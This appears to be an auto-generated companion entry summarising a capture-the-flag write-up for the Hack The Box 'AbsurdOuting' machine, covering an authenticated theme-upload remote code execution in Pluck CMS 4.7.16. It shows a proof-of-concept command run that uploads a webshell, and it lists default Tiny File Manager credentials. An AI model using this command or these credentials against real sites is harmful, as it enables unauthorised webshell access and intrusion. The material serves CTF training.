# AbsurdOuting

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-58A1895567FE21C0`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Battlegrounds/AbsurdOuting.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Battlegrounds/AbsurdOuting.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** CTF 11
**Difficulty:** 

## Description

Pluck CMS 4.7.16 - Remote Code Execution (RCE) (Authenticated) - PHP webapps Exploit

## Concept

Pluck CMS 4.7.16 - Remote Code Execution (RCE) (Authenticated) - PHP webapps Exploit

## Objective

Reproduce the documented solution for AbsurdOuting and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Port 80 /pluck pluck 4.7.16
- Port 80 /tiny Tiny File Manager

## Tools

netcat, socat, python, file

## Phases

### analysis: Port 80 /pluck pluck 4.7.16

Pluck CMS 4.7.16 - Remote Code Execution (RCE) (Authenticated) - PHP webapps Exploit

```bash
┌──(randark㉿kali)-[~/pocs]
└─$ python3 Pluck-CMS-Pluck-4.7.16-Theme-Upload-Remote-Code-Execution-Authenticated--POC.py {target_ip} 80 admin /pluck

Authentification was succesfull, uploading webshell

Uploaded Webshell to: http://{target_ip}:80/pluck/data/themes/shell/shell.php
```

### analysis: Port 80 /tiny Tiny File Manager

默认凭据 任意文件上传

Documented artifact:
admin/admin@123
user/12345

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Battlegrounds/AbsurdOuting.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Battlegrounds/AbsurdOuting.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
